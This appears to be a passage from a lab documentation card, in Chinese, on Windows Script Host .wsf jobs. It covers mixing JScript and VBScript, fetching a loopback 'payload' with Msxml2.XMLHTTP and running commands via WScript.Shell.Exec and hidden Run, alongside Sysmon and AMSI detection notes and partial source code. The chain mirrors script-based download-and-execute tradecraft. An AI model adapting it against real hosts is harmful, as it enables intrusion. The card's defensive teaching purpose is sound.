# WSF/JScript XML 脚本参数与 COM（R-C2X-176）

语言/运行时：JScript 5.8 + VBScript（WSH 5.8 混编 `.wsf` 作业） ｜ 平台与架构：Windows 10/11 x64（含 `%SystemRoot%\SysWOW64\cscript.exe` 32 位回退） ｜ 依赖与版本：Windows Script Host 5.8（系统内置）、`WScript.Shell`、`Msxml2.XMLHTTP.6.0`、`Scripting.FileSystemObject` ｜ 前提与权限：WSH 与 ActiveX/COM 未被组策略禁用；仅访问 `127.0.0.1` 自建测试服务与自编脚本；无需管理员 ｜ 动作：`<package><job id="<JOB_ID>">` 内联 `<script language="JScript"><![CDATA[...]]></script>` 与 `<script language="VBScript">` 混编（及 `<script language="JScript" src="<JS_SRC>"/>` 外链）→ `cscript //nologo //B //Job:<JOB_ID> <WSF_FILE> <ARG>` → `WScript.Arguments.Item(0)` / `WScript.ScriptFullName` → `new ActiveXObject("Msxml2.XMLHTTP.6.0").open("GET", "<PAYLOAD_URL>", false)` 同步取回环测试文本 → `new ActiveXObject("WScript.Shell").Exec("<COMMAND>")` 与 `.Run`；`//E:jscript` 忽略 XML 结构直接按纯脚本解析、`//Job` 不存在返回 `0x800A...` 脚本宿主错误、`//T:<SEC>` 超时终止 ｜ 占位符：`<WSF_FILE>`、`<JOB_ID>`、`<ARG>`、`<JS_SRC>`、`<PAYLOAD_URL>`、`<COMMAND>`、`<CONFIG_FILE>`、`<LOG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-176，用一个可校验、可运行的 WSF（Windows Script File）单文件 `WSF脚本参数与COM.wsf`（UTF-8 无 BOM）说明 Windows Script Host 如何解析 `.wsf` XML 作业、把命令行参数与脚本路径交给脚本、并在同一 `<job>` 内混编 JScript 与 VBScript 调用系统 COM 对象。文件内含三个作业：主作业 `CSKF-R-C2X-176` 用内联 `<script language="JScript"><![CDATA[...]]></script>` 与 `<script language="VBScript"><![CDATA[...]]></script>` 混编完成「四层配置合并 → `<ARG>` 与 `WScript.ScriptFullName` 采集 → `Msxml2.XMLHTTP.6.0` 同步 GET → `WScript.Shell.Exec` / `.Run` → D02 JSON Lines 日志」；`CSKF-R-C2X-176-SRC` 演示 `<script language="JScript" src="<JS_SRC>"/>` 外链脚本与内联 VBScript 混编；`CSKF-R-C2X-176-TIMEOUT` 用于演示 `//T:<SEC>` 超时终止。

用途是防守方与学习者在隔离靶场中理解该机制的**组成、运行条件与检测观测**：为什么 `//Job:` 与 `.wsf` 同时出现在 `cscript.exe`/`wscript.exe` 命令行，为什么 AMSI 能同时看到 XML 内联脚本块与 `<JS_SRC>` 外部脚本，以及 `//E:jscript`、缺失 `//Job`、超时终止分别对应哪些宿主错误与可观测行为。所有示例只使用 `127.0.0.1` 回环、自建测试服务、无害测试命令（`cmd.exe /c exit /b 0`）与占位符，不写真实域名、公网 IP、令牌、密钥或外部服务地址；不实现持久化、凭据窃取、混淆或真实恶意载荷；导入与检索不执行代码。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与详尽注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡为静态撰写与文档核对，**未在本机运行宿主、未启动测试服务、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **三层开关形态不能混写**：`//` 开头是 WSH **宿主开关**，必须写在脚本文件之前，如 `//nologo`、`//B`、`//Job:<JOB_ID>`、`//T:<SEC>`、`//E:jscript`；`/name:value` 或 `-name:value` 是 **脚本命名参数**，由 `WScript.Arguments.Named` 解析；其余为 **位置参数**，由 `WScript.Arguments`（等价于 `WScript.Arguments.Unnamed`）收集。本卡把 `<ARG>` 固定为第一个位置参数，因此 `WScript.Arguments.Item(0)` 就是 `<ARG>`；用 `--config` 双横线在不同 WSH 版本下可能被解析成 `-config`，故统一用 `/config:<CONFIG_FILE>`。若 `WScript.Arguments.Count = 0` 时直接访问 `.Item(0)`，会抛参数越界错误，必须先判 `Count`。
2. **`.wsf` 结构、作业选择与 `<JS_SRC>` 解析**：`.wsf` 必须是 XML 良构文档，根元素 `<package>` 下可有多个 `<job id="...">`，每个 `<job>` 内用 `<script language="JScript">` / `<script language="VBScript">` 声明引擎；内联脚本体放在 `<![CDATA[ ... ]]>` 中以免 XML 解析 `<`、`&` 等字符。`//Job:<JOB_ID>` 只执行 id 匹配的那个作业，其余作业不加载、不运行；省略 `//Job:` 时执行第一个 `<job>`。`<script language="JScript" src="<JS_SRC>"/>` 的 `src` 由宿主按 **`.wsf` 所在目录** 解析并先于同作业内联脚本加载；若目标文件不存在，宿主在脚本执行前即报错，后面的 VBScript 块没有机会运行。XML 属性值不能含裸 `<`/`>`，故卡内 `CSKF-R-C2X-176-SRC` 作业用真实相对路径 `./lab_jscript.js` 代表 `<JS_SRC>`，读者替换为自编脚本路径；同理 `<JOB_ID>` 在源码中体现为具体作业 id `CSKF-R-C2X-176` 等。
3. **JScript 与 VBScript 混编的可见性与入口**：同一 `<job>` 内多个 `<script>` 块共享全局作用域，WSH 按文档顺序定义/执行各块；本卡先放 JScript 块（只定义函数与全局变量，不执行主链），再放 VBScript 块（定义辅助函数并在末尾调用 `Main`），因此 VBScript 可直接调用 `CSKF_MergeConfig()`、`CSKF_RunSelftest()`、`CSKF_RunChain()`，JScript 也可回调 VBScript 的 `CSKF_VbArgRaw()`、`CSKF_VbPathInfo()`。跨引擎只传**标量**（字符串、数字），不要把 VBScript 的字节数组或 COM 对象跨引擎传递。JScript 5.8 没有 `JSON.parse`/`Object.keys`/`Date.prototype.toISOString`，故本卡自备扁平 JSON 解析器与 UTC 时间拼接函数。
4. **`Msxml2.XMLHTTP.6.0` 同步 GET 的语义与错误码**：`open("GET", "<PAYLOAD_URL>", false)` 第三个参数 `false` 表示同步，`send()` 阻塞到收到响应或超时；`status` 为 HTTP 状态码，`responseText` 为文本响应（本卡只取回环自建服务的纯文本，限 1 MiB）。服务未监听时典型 COM 错误 `0x80072EFD`（无法连接）、超时为 `0x80072EE2`；本卡归 `E_NET`/`E_TIMEOUT`（退出码 2）。`responseBody` 返回字节数组但不跨引擎传递。`<PAYLOAD_URL>` 只允许 `http://`/`https://` 且主机为回环、私网或 `.test` 测试域名，拒绝 `user:pass@`、查询串与片段，防止误连真实资产或在日志中泄漏凭据。
5. **`WScript.Shell.Exec` 与 `.Run` 的返回值差异**：`Exec("<COMMAND>")` 返回 `WshScriptExec` 对象，暴露 `StdOut`/`StdErr` 文本流与 `Status`（0 运行中、1 已结束）、`ExitCode`（结束后可用）；`StdOut.ReadAll()` 会阻塞到子进程关闭标准输出，故 `<COMMAND>` 须为输出有界且快速结束的自编无害命令（默认 `cmd.exe /c exit /b 0`）。`Run("<COMMAND>", 0, false)` 的窗口样式 `0` 隐藏窗口，第三个参数 `false` 表示异步；其返回值 `0` 仅表示“已提交创建”，**不是子进程退出码**，不能据此判断命令成功，只能在 Sysmon 1 / 安全日志 4688 按 `ParentImage` 关联子进程。
6. **`//E:jscript` 对 `.wsf` 的影响（忽略 XML 结构）**：`//E:jscript` 强制宿主把目标文件当作纯 JScript 源解析，**不再按 `.wsf` 的 `<package>/<job>/<script>` XML 结构分发**；对本卡的多语言 `.wsf` 使用该开关时，`<?xml ...?>` 与 `<package>` 等 XML 行会被当作 JScript 语句，产生 `0x800A...` 级脚本编译错误且任何 `<job>` 都不执行。`//E:jscript` 只适用于内容为纯 JScript 的文件（扩展名可以是 `.js`、`.txt` 乃至 `.wsf`，但不得含 XML 标签）；此时 `//Job:` 与 `<script language>` 均不生效。这通常被用作「同名文件按不同引擎解析」的对照观测点，本卡不提供绕过 XML 语法的混淆写法。
7. **失败分支 `//Job` 不存在与 `//T:<SEC>` 超时**：`cscript //nologo //B //Job:CSKF-NO-SUCH-JOB <WSF_FILE>` 由 WSH 宿主直接报 `0x800A...` 级脚本宿主错误（输入错误：作业不存在；具体子码与提示文本随 WSH 版本变化，写卡时按目标 build 回填），非零退出且所有脚本块均不执行，本卡程序日志也不会产生。`//T:<SEC>` 限制整个作业的执行秒数，超时后宿主终止脚本并报超时输入错误；若 `Exec` 正等待一个有界输出的子进程，宿主被终止时子进程可能仍在运行，须按收尾步骤只核对自己启动的子进程。`WScript.Echo` 在 `wscript.exe` 下无控制台，配合 `//B` 会抑制弹窗，故 `--help`/`--selftest` 摘要用 `cscript.exe` 观察。

## 配置、占位符与日志

占位符只列本卡用到项：`<WSF_FILE>`、`<JOB_ID>`、`<ARG>`、`<JS_SRC>`、`<PAYLOAD_URL>`、`<COMMAND>` 按需求行与 D02 命名规则在卡内声明（跨卡复用前先登记 D02 第 2 节并同步术语表）；`<CONFIG_FILE>`、`<LOG_FILE>`、`<LOG_LEVEL>` 取自 D02 2.4。卡头中的 `<JOB_ID>` 在源码中体现为具体 id（默认 `CSKF-R-C2X-176`），`<WSF_FILE>` 与 `<ARG>` 在运行时由 `WScript.ScriptFullName`、`WScript.Arguments.Item(0)` 读取，不写进源码常量。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期默认宏（源文件 `var`） | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<WSF_FILE>`（本卡新增） | path，默认 `./WSF脚本参数与COM.wsf`；长度 ≤260，相对路径基于当前工作目录 | —（宿主参数，不在 JSON 内） | — | — | 位于 `//Job:<JOB_ID>` 之后、`<ARG>` 之前 | 传给 `cscript.exe`/`wscript.exe` 的 `.wsf` 路径；运行时由 `WScript.ScriptFullName` 回读 |
| `<JOB_ID>`（本卡新增） | string，默认 `CSKF-R-C2X-176`；与 `<job id="...">` 精确匹配，大小写敏感 | —（宿主开关，不在 JSON 内） | — | — | `//Job:<JOB_ID>` | 选择执行的作业；另提供 `CSKF-R-C2X-176-SRC` 与 `CSKF-R-C2X-176-TIMEOUT` 作为对照 |
| `<ARG>`（本卡新增） | string，默认空串；长度 ≤256、单行、不含 CR/LF | —（位置参数，不在 JSON 内） | — | — | `<WSF_FILE>` 后第一个位置参数 | 由 `WScript.Arguments.Item(0)` 读取，记录到 `arg.read` 日志并回显于自检摘要 |
| `<JS_SRC>`（本卡新增） | path，默认 `./lab_jscript.js`；长度 ≤260，相对路径基于 `.wsf` 所在目录 | —（XML `src` 属性，不在 JSON 内） | — | — | 无 | `<script language="JScript" src="./lab_jscript.js"/>` 外链自编 JScript；本卡不随附该文件，读者自行提供 |
| `<PAYLOAD_URL>`（本卡新增） | url，默认 `http://127.0.0.1:8443/lab/payload.txt`；仅 `http://`/`https://`，≤512，主机限回环/私网/`.test`，不含 userinfo、查询串与片段 | `payload_url` | `CSKF_PAYLOAD_URL` | `CSKF_PAYLOAD_URL_DEFAULT` | `/payload-url:<PAYLOAD_URL>` | `Msxml2.XMLHTTP.6.0` 同步 `open("GET", ..., false)` 的回环自建服务地址 |
| `<COMMAND>`（本卡新增） | string，默认 `cmd.exe /c exit /b 0`；长度 1–1024，单行、不含换行 | `command` | `CSKF_COMMAND` | `CSKF_COMMAND_DEFAULT` | `/command:<COMMAND>` | `WScript.Shell.Exec` 与 `.Run` 的无害本地测试命令 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`/config:` > `CSKF_CONFIG` > 默认；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `/config:<CONFIG_FILE>` | 可选 JSON 配置；≤1 MiB、ASCII 子集 UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容 |
| `<LOG_FILE>`（D02 2.4） | path，默认 `./cskf.jsonl`；JSON Lines UTF-8 无 BOM 追加写 | `log_file` | `CSKF_LOG_FILE` | `CSKF_LOG_FILE_DEFAULT` | `/log-file:<LOG_FILE>` | 本卡自产 JSONL 日志落点，仅当前用户可读写，用完删除 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `/log-level:<LEVEL>` | 日志过滤阈值，低于该级别不写 |

本卡自有程序选项（命令行专有）：`/selftest`（只读配置、宿主信息、跨引擎桥与 COM 可用性探测，不下载、不写业务文件、不启动子进程）、`/help`、`/mode:chain|local`（默认 `chain`；`local` 用确定性本地测试文本替代 HTTP 下载）、`/timeout-demo`（仅用于 `CSKF-R-C2X-176-TIMEOUT` 作业）。合并顺序固定为命令行 > `CSKF_*` 环境变量 > JSON 字段 > 源文件顶部 `var` 默认宏；默认配置文件不存在时跳过文件层并记 WARN，显式 `/config:` 或 `CSKF_CONFIG` 不存在退出 1（`E_ARG`），读取被拒退出 4（`E_PERM`）；JSON 语法错误、BOM、非 ASCII、重复键、顶层非对象、超 1 MiB、嵌套对象/数组退出 3（`E_JSON`），JSON 字段类型非字符串退出 3（`E_VERIFY`）。JScript 5.8 以 ASCII 模式读取配置文件，非 ASCII 内容按 `E_JSON` 拒绝（本卡字段均为 ASCII 靶场值）；日志 `msg` 全英文 ASCII，故 JSONL 为合法 UTF-8 无 BOM。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验）：

```json
{
  "payload_url": "http://127.0.0.1:8443/lab/payload.txt",
  "command": "cmd.exe /c exit /b 0",
  "log_file": "./cskf.jsonl",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用；`payload_url` 指向本机自建测试服务，不含真实令牌与主机信息；JSON 不支持注释、尾随逗号与 `NaN`/`Infinity`（RFC 8259），测试后删除配置文件。
检测/噪声：读取配置不产生网络包、子进程或业务文件写入；`config.loaded` 只记录合并后的模式、日志级别与是否加载了 JSON，不打印配置原文、`<COMMAND>` 全文或响应内容。

`<LOG_FILE>` 按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `wsfcom`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`remote_addr`、`bytes`、`duration_ms`。事件名：`config.loaded`、`config.default_missing`、`config.unknown_field`、`fatal`、`host.info`、`arg.read`、`cross.engine`、`com.probe`、`selftest.ok`、`local.bytes`、`http.get`、`shell.exec`、`shell.run`、`chain.ok`。这些是脚本自产日志，不是 Sysmon/AMSI 遥测。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"wsfcom","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: mode=chain log_level=INFO json_loaded=true"}
{"ts":"2026-12-23T08:00:00.128Z","level":"INFO","component":"wsfcom","event":"arg.read","session_id":"","task_id":"","rc":0,"msg":"WScript.Arguments.Item(0) read: count=1 len=8"}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"wsfcom","event":"http.get","session_id":"","task_id":"","rc":0,"msg":"Msxml2.XMLHTTP.6.0 synchronous GET ok: status=200","remote_addr":"127.0.0.1:8443","bytes":64,"duration_ms":12}
{"ts":"2026-12-23T08:00:00.145Z","level":"INFO","component":"wsfcom","event":"shell.exec","session_id":"","task_id":"","rc":0,"msg":"WScript.Shell.Exec finished: stdout_len=0 stderr_len=0","duration_ms":9}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"wsfcom","event":"shell.run","session_id":"","task_id":"","rc":0,"msg":"WScript.Shell.Run submitted (hidden, async); rc is not child exit code"}
{"ts":"2026-12-23T08:00:00.151Z","level":"INFO","component":"wsfcom","event":"chain.ok","session_id":"","task_id":"","rc":0,"msg":"lab chain finished"}
```

条件：仅在已授权隔离靶场运行；`<LOG_FILE>` 由当前用户读写，用完删除且不提交入库；每行一个完整 JSON 对象，可用 `jq -c . cskf.jsonl` 校验；`DEBUG` 级别才输出 `host.info` 与 `com.probe`。
检测/噪声：日志为本程序自产记录，不能替代 Sysmon 1/3/11/22 与 AMSI；`err` 只含 `E_*` 短码与简短原因，不打印 `<ARG>` 原文、响应正文、`<COMMAND>` 全文、令牌或绝对主机信息。

| 退出码 | 短码 | 触发场景（本卡程序实际返回；WSH 宿主自身错误另见「预期行为与失败分支」） |
| --- | --- | --- |
| 0 | `E_OK` | `/help`；`/selftest` 通过；`chain` 或 `local` 模式下参数/配置校验、HTTP 或本地测试文本准备、`WScript.Shell.Exec` 与 `.Run` 全部完成；`CSKF-R-C2X-176-SRC` 作业在 `<JS_SRC>` 就位后 `/selftest` 通过 |
| 1 | `E_ARG` | 未知命名选项、`/timeout-demo` 出现在主作业、位置参数多于 1 个、`<ARG>` 超 256 字符或含换行、`log_level` 非枚举、`mode` 非 `chain|local`、`<PAYLOAD_URL>` 主机非回环/私网或含 userinfo/查询串、`<COMMAND>` 为空或超 1024 字符、`<LOG_FILE>` 含 `..` 或超 260 字符、显式 `<CONFIG_FILE>` 不存在、`CSKF-R-C2X-176-TIMEOUT` 缺 `/timeout-demo` |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | `Msxml2.XMLHTTP.6.0` `open`/`send` 失败（`0x80072EFD` 连接失败归 `E_NET`、`0x80072EE2` 超时归 `E_TIMEOUT`）、HTTP 状态非 200、响应体为空；`WScript.Shell.Exec`/`Run` 的非权限系统错误与 VBScript 侧未预期宿主异常归 `E_INTERNAL` |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` | 配置 JSON 语法错误、BOM、非 ASCII、重复键、顶层非对象、空文件、超 1 MiB、嵌套对象/数组（`E_JSON`）；JSON 字段类型非字符串、WSH 版本低于 5.8、非 `cscript.exe`/`wscript.exe` 宿主、跨引擎 VBScript 桥返回异常（`E_VERIFY`）；HTTP 响应体超 1 MiB（`E_FRAME`） |
| 4 | `E_PERM` | `new ActiveXObject("WScript.Shell")`、`new ActiveXObject("Msxml2.XMLHTTP.6.0")` 或 `Scripting.FileSystemObject` 返回 `0x800A...` 类 COM 创建/权限错误；`<LOG_FILE>` 写入被拒；配置文件读取被拒 |

构建：无编译步骤，源文件保存为 `WSF脚本参数与COM.wsf`（UTF-8 无 BOM），可用 Windows PowerShell 5.1 校验 XML 良构性：`powershell -NoProfile -Command "[xml](Get-Content -Raw -Encoding UTF8 'WSF脚本参数与COM.wsf') | Out-Null; if ($?) { 'xml ok' }"`。

校验：`cscript.exe //nologo //B //Job:CSKF-R-C2X-176 WSF脚本参数与COM.wsf lab-arg-01 /selftest`（只读合并配置、读取 `WScript.Arguments.Item(0)` 与 `WScript.ScriptFullName`、探测跨引擎桥与 COM 可用性；期望 `stdout` 含 `selftest ok`、退出码 0，不下载、不写业务文件、不启动子进程；`wscript.exe //B //Job:CSKF-R-C2X-176 WSF脚本参数与COM.wsf lab-arg-01 /selftest` 等价；非法参数退出 1、JSON 非法退出 3、COM 被禁用退出 4）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `WSF脚本参数与COM.wsf 第 n/12 段` 标注注释）即得完整 `WSF脚本参数与COM.wsf`。第 1–8 段连续构成主作业 `CSKF-R-C2X-176` 的 JScript 块，第 9–10 段构成同作业的 VBScript 块，第 11 段为 `<JS_SRC>` 外链作业，第 12 段为 `//T:<SEC>` 超时演示作业并闭合 `<package>`。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向。

### 1. WSF 包与主作业头、JScript 常量与 D02 JSONL 日志

本段给出 XML 声明、`<package>` 与主 `<job id="CSKF-R-C2X-176">` 的 JScript `<script>` 块开头，声明 D02 靶场默认宏、日志级别表与全局配置对象，并实现 UTC 毫秒时间、JSON 字符串转义与 `<LOG_FILE>` 追加写。JScript 5.8 缺少 `toISOString` 与 `JSON.stringify`，故手工拼接 UTF-8 无 BOM 的 JSON Lines；日志写失败不改变主流程退出码。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://schemas.microsoft.com/win/2001/04/so">
  <job id="CSKF-R-C2X-176">
    <script language="JScript"><![CDATA[
// WSF脚本参数与COM.wsf 第 1/12 段：WSF 包与主作业头、JScript 常量与 D02 JSONL 日志
// 主作业 id 对应清单行 <JOB_ID> 的示例值；WSH 按 //Job: 选择本作业，其余作业不加载。
// 本块只定义常量与函数，不执行主链；入口位于第 10 段的 VBScript Main。

// D02 四层配置的编译期默认宏（仅靶场默认，不含真实地址与凭据）。
var CSKF_CONFIG_DEFAULT = "./cskf.json";
var CSKF_LOG_FILE_DEFAULT = "./cskf.jsonl";
var CSKF_LOG_LEVEL_DEFAULT = "INFO";
var CSKF_PAYLOAD_URL_DEFAULT = "http://127.0.0.1:8443/lab/payload.txt";
var CSKF_COMMAND_DEFAULT = "cmd.exe /c exit /b 0";
// 上限常量：配置 1 MiB、HTTP 响应体 1 MiB、单行日志 4 KiB，对应 D02 第 2/4 节。
var CSKF_MAX_CFG_BYTES = 1048576;
var CSKF_MAX_BODY_BYTES = 1048576;
var CSKF_MAX_LOG_LINE = 4096;
// 日志级别阈值表：DEBUG=0 < INFO=1 < WARN=2 < ERROR=3。
var CSKF_LEVELS = { "DEBUG": 0, "INFO": 1, "WARN": 2, "ERROR": 3 };
// 全局合并结果与日志状态：位于 JScript 全局作用域，供同 job 的 VBScript 调用。
var g_cfg = null;
var g_logLevel = 1;
var g_logFile = CSKF_LOG_FILE_DEFAULT;
var g_cli = {};

// CSKF_Trunc：把字符串裁到 n 个字符，用于日志字段长度上限，返回裁后字符串。
function CSKF_Trunc(s, n) {
    return (s.length > n) ? s.substr(0, n) : s;
}

// CSKF_UtcNow：返回 RFC 3339 UTC 毫秒时间戳（YYYY-MM-DDTHH:MM:SS.mmmZ）。
// 输入与输出均为无；JScript 5.8 无 toISOString，故用 UTC getters 与补零拼接，无失败分支。
function CSKF_UtcNow() {
    var d = new Date();
    var y = String(d.getUTCFullYear());
    var mo = ("0" + String(d.getUTCMonth() + 1)).slice(-2);
    var da = ("0" + String(d.getUTCDate())).slice(-2);
    var h = ("0" + String(d.getUTCHours())).slice(-2);
    var mi = ("0" + String(d.getUTCMinutes())).slice(-2);
    var s = ("0" + String(d.getUTCSeconds())).slice(-2);
    var ms = ("00" + String(d.getUTCMilliseconds())).slice(-3);
    return y + "-" + mo + "-" + da + "T" + h + ":" + mi + ":" + s + "." + ms + "Z";
}

// CSKF_JsonEscape：把任意字符串转义为 JSON 字符串字面量内容（不含外侧引号）。
// 输入字符串 s；输出转义后的 ASCII 字符串；控制字符写为 \u00XX，保证单行 JSON 合法。
function CSKF_JsonEscape(s) {
    return String(s).replace(/[\\"\x00-\x1f]/g, function (ch) {
        // 反斜杠与双引号用短转义，其余控制字符统一写 Unicode 转义以免出现换行。
        if (ch === "\\") return "\\\\";
        if (ch === "\"") return "\\\"";
        var code = ch.charCodeAt(0).toString(16);
        while (code.length < 4) code = "0" + code;
        return "\\u" + code;
    });
}

// CSKF_EmitLog：按 D02 第 4 节向 <LOG_FILE> 追加一行 JSON Lines。
// 输入 level/event/rc/msg 与可选 err/remote_addr/bytes/duration_ms；无返回值；
// 低于 g_logLevel 直接丢弃，可选字段不适用时省略不写 null；写文件失败只提示不改退出码。
function CSKF_EmitLog(level, event, rc, msg, err, remoteAddr, bytes, durationMs) {
    var lvl = (level in CSKF_LEVELS) ? level : "INFO";
    if (CSKF_LEVELS[lvl] < g_logLevel) return;
    // 固定字段每行必出，component 固定 wsfcom，session_id/task_id 本卡无会话上下文写空串。
    var line = '{"ts":"' + CSKF_UtcNow() + '","level":"' + lvl +
        '","component":"wsfcom","event":"' + CSKF_JsonEscape(event) +
        '","session_id":"","task_id":"","rc":' + String(rc) +
        ',"msg":"' + CSKF_JsonEscape(CSKF_Trunc(msg, 256)) + '"';
    if (err) line += ',"err":"' + CSKF_JsonEscape(CSKF_Trunc(err, 256)) + '"';
    if (remoteAddr) line += ',"remote_addr":"' + CSKF_JsonEscape(CSKF_Trunc(remoteAddr, 64)) + '"';
    if (bytes >= 0) line += ',"bytes":' + String(Math.floor(bytes));
    if (durationMs >= 0) line += ',"duration_ms":' + String(Math.floor(durationMs));
    line += "}";
    // TristateFalse=0 写 ASCII（UTF-8 无 BOM 子集）；8=ForAppending，true=不存在则创建。
    try {
        var fso = new ActiveXObject("Scripting.FileSystemObject");
        var ts = fso.OpenTextFile(g_logFile, 8, true, 0);
        ts.Write(line + "\n");
        ts.Close();
    } catch (e) {
        // 日志落点不可写时打印到控制台提示，不伪造成功也不改变主链退出码。
        try { WScript.Echo("log write failed: " + CSKF_ComErrHex(e)); } catch (ignored) {}
    }
}
```

条件：见卡头前提；`<LOG_FILE>` 父目录须存在且当前用户可写；`component` 固定 `wsfcom`，本段不涉及网络与子进程。
检测/噪声：仅产生 `<LOG_FILE>` 的文件写入（Sysmon 11 可按 `TargetFilename` 识别自产日志），不产生 Sysmon 1/3 事件；日志内容不含配置原文、`<ARG>` 或 `<COMMAND>` 全文。

### 2. 只读文本读取与严格扁平 JSON 对象解析

本段实现配置文件的 ASCII 读取与扁平 JSON 对象解析。JScript 5.8 无 `JSON.parse`，解析器逐字符校验 BOM、非 ASCII、重复键、尾随逗号、非法数字与尾随内容，并显式拒绝嵌套对象/数组（本卡配置仅含字符串标量）；任何语法问题返回 `E_JSON`（退出码 3），不静默忽略未知结构。

```javascript
// WSF脚本参数与COM.wsf 第 2/12 段：只读文本读取与严格扁平 JSON 对象解析
// 解析器只接受顶层扁平对象，值为字符串/数字/true/false/null；嵌套结构按 E_JSON 拒绝。

// CSKF_ReadTextAscii：读取 ASCII 子集 UTF-8 无 BOM 文本文件，返回 {ok, code, err, text}。
// 输入 path 与 maxBytes；输出对象含退出码 code 与短码 err；文件不存在归 E_ARG(1)，
// 体积超限归 E_FRAME(3)，BOM/非 ASCII 归 E_JSON(3)，读取被拒归 E_PERM(4)。
function CSKF_ReadTextAscii(path, maxBytes) {
    var fso, size, ts, text;
    try { fso = new ActiveXObject("Scripting.FileSystemObject"); }
    catch (e) { return { ok: false, code: 4, err: "E_PERM", reason: "FSO unavailable" }; }
    if (!fso.FileExists(path)) return { ok: false, code: 1, err: "E_ARG", reason: "file not found" };
    // 先查长度再读取，避免把超大文件整体载入内存。
    try { size = fso.GetFile(path).Size; }
    catch (e) { return { ok: false, code: 4, err: "E_PERM", reason: "stat denied" }; }
    if (size > maxBytes) return { ok: false, code: 3, err: "E_FRAME", reason: "file too large" };
    try {
        ts = fso.OpenTextFile(path, 1, false, 0); // 1=ForReading，0=TristateFalse（ASCII）
        text = ts.ReadAll();
        ts.Close();
    } catch (e) {
        return { ok: false, code: 4, err: "E_PERM", reason: "read denied" };
    }
    // 拒绝 UTF-8 BOM 与任何非 ASCII 字符，使读取结果严格落在 UTF-8 无 BOM 子集内。
    if (text.length > 0 && text.charCodeAt(0) === 0xFEFF) {
        return { ok: false, code: 3, err: "E_JSON", reason: "BOM not allowed" };
    }
    if (/[^\x09\x0a\x0d\x20-\x7e]/.test(text)) {
        return { ok: false, code: 3, err: "E_JSON", reason: "non-ASCII rejected" };
    }
    return { ok: true, code: 0, err: "", text: text };
}

// CSKF_SkipJsonWs：跳过 JSON 空白（空格、Tab、CR、LF），原地推进 st.i，无返回值。
function CSKF_SkipJsonWs(st) {
    while (st.i < st.s.length && /[ \t\r\n]/.test(st.s.charAt(st.i))) st.i++;
}

// CSKF_ReadJsonString：从 st.i 处的双引号开始读字符串，推进 st.i 返回 {ok, value}。
// 只支持 JSON 标准转义 \" \\ \/ \b \f \n \r \t \uXXXX；原始控制字符按非法拒绝。
function CSKF_ReadJsonString(st) {
    var out = "", ch, code, k;
    if (st.s.charAt(st.i) !== "\"") return { ok: false };
    st.i++;
    while (st.i < st.s.length) {
        ch = st.s.charAt(st.i++);
        if (ch === "\"") return { ok: true, value: out };
        // 原始控制字符不得出现在 JSON 字符串字面量内。
        if (ch.charCodeAt(0) < 0x20) return { ok: false };
        if (ch !== "\\") { out += ch; continue; }
        // 反斜杠转义：短转义直接映射，\u 需取满 4 位十六进制。
        if (st.i >= st.s.length) return { ok: false };
        ch = st.s.charAt(st.i++);
        if (ch === "\"" || ch === "\\" || ch === "/") { out += ch; continue; }
        if (ch === "b") { out += "\b"; continue; }
        if (ch === "f") { out += "\f"; continue; }
        if (ch === "n") { out += "\n"; continue; }
        if (ch === "r") { out += "\r"; continue; }
        if (ch === "t") { out += "\t"; continue; }
        if (ch !== "u" || st.i + 4 > st.s.length) return { ok: false };
        code = st.s.substr(st.i, 4);
        if (!/^[0-9a-fA-F]{4}$/.test(code)) return { ok: false };
        out += String.fromCharCode(parseInt(code, 16));
        st.i += 4;
        for (k = 0; k < out.length; k++) {
            if (out.charCodeAt(k) < 0x20) return { ok: false };
        }
    }
    return { ok: false }; // 引号未闭合
}

// CSKF_ParseFlatJson：把文本解析为扁平对象字典（Scripting.Dictionary）或返回 null。
// 输入为配置文件全文；输出为键->标量的字典，失败返回 null；拒绝重复键、嵌套与 NaN/Infinity。
function CSKF_ParseFlatJson(text) {
    var st = { s: text, i: 0 };
    var d = new ActiveXObject("Scripting.Dictionary");
    var keyRes, val, num, ch, start;
    CSKF_SkipJsonWs(st);
    if (st.s.charAt(st.i++) !== "{") return null;
    CSKF_SkipJsonWs(st);
    if (st.s.charAt(st.i) === "}") { st.i++; CSKF_SkipJsonWs(st); return (st.i === st.s.length) ? d : null; }
    while (true) {
        CSKF_SkipJsonWs(st);
        keyRes = CSKF_ReadJsonString(st);
